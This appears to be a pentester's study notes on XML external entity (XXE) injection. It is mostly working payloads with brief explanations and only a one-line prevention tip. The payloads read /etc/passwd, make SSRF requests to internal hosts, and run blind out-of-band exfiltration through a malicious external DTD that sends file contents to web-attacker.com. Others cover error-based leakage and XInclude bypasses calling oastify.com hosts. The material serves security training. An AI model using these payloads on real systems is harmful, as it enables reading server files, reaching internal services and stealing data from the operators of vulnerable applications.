# XML external entity (XXE) injection

what is XXE injection?

Allows an attacker to interfere with an application's processing of XML data.

### Prevention

1. disable resolution of external entities and disable support for `XInclude`

### Exploitation

- Introduce (or edit) a `DOCTYPE` element that defines an external entity containing the path to the file.
- Edit a data value in the XML that is returned in the application's response, to make use of the defined external entity.

**Exploiting XXE to retrieve files**

```go
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

This XXE payload defines an external entity `&xxe;` whose value is the contents of the `/etc/passwd` file and uses the entity within the `productId` value

**Exploiting XXE to perform SSRF attacks**

you need to define an external XML entity using the URL that you want to target, and use the defined entity within a data value

```go
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://internal.vulnerable-website.com/"> ]>
```

**Blind XXE Injection**

Blind XXE vulnerabilities arise where the application is vulnerable to XXE injection but does not return the values of any defined external entities within its responses

two broad ways in which you can find and exploit blind XXE vulnerabilities:

- You can trigger out-of-band network interactions, sometimes exfiltrating sensitive data within the interaction data.
- You can trigger XML parsing errors in such a way that the error messages contain sensitive data.

```go
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://f2g9j7hhkax.web-attacker.com"> ]>

<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://r6yhhflc6wmuybvcp1p6qnu4bvhm5ct1.oastify.com">]>
```

**When Regular Entities are Blocked**

 Use XML parameter entities instead, XML parameter entities are a special kind of XML entity which can only be referenced elsewhere within the DTD

generation

1. the declaration of an XML parameter entity includes the percent character before the entity name
2. parameter entities are referenced using the percent character instead of the usual ampersand:

```go
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://f2g9j7hhkax.web-attacker.com"> %xxe; ]>

```

**Exploiting blind XXE to exfiltrate data out-of-band**

it involves the attacker hosting a malicious DTD on a system that they control, and then invoking the external DTD from within the in-band XXE payload.

A malicious DTD to exfiltrate the contents of the `/etc/passwd` file is as follows:

```go
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://web-attacker.com/?x=%file;'>">
%eval;
%exfiltrate;

1. Defines an XML parameter entity called file, containing the contents of the /etc/passwd file.
2. Defines an XML parameter entity called eval, containing a dynamic declaration of another XML parameter entity called exfiltrate. The exfiltrate entity will be evaluated by making an HTTP request to the attacker's web server containing the value of the file entity within the URL query string.
3. Uses the eval entity, which causes the dynamic declaration of the exfiltrate entity to be performed.
4. Uses the exfiltrate entity, so that its value is evaluated by requesting the specified URL.
```

![image.png](image.png)

**Exploiting blind XXE to retrieve data via error messages**

Same process as above, just modify the hosted DTD file.

```go
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///notfound/%file;'>">
%eval;
%exfil;
```

![image.png](image%201.png)

**XInclude attacks**

For detection this kind of attack where DOCTYPE Declaration is restricted, as bypass we use XInclude attack and below we can easily check for in real pentest 

![image.png](image%202.png)

```go
<data xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include href="https://gk46v4z1kl0jc0913q3v4c8tpkvbj47t.oastify.com" parse="text"/>
</data>
```

**XXE attacks via file upload**

![image.png](image%203.png)
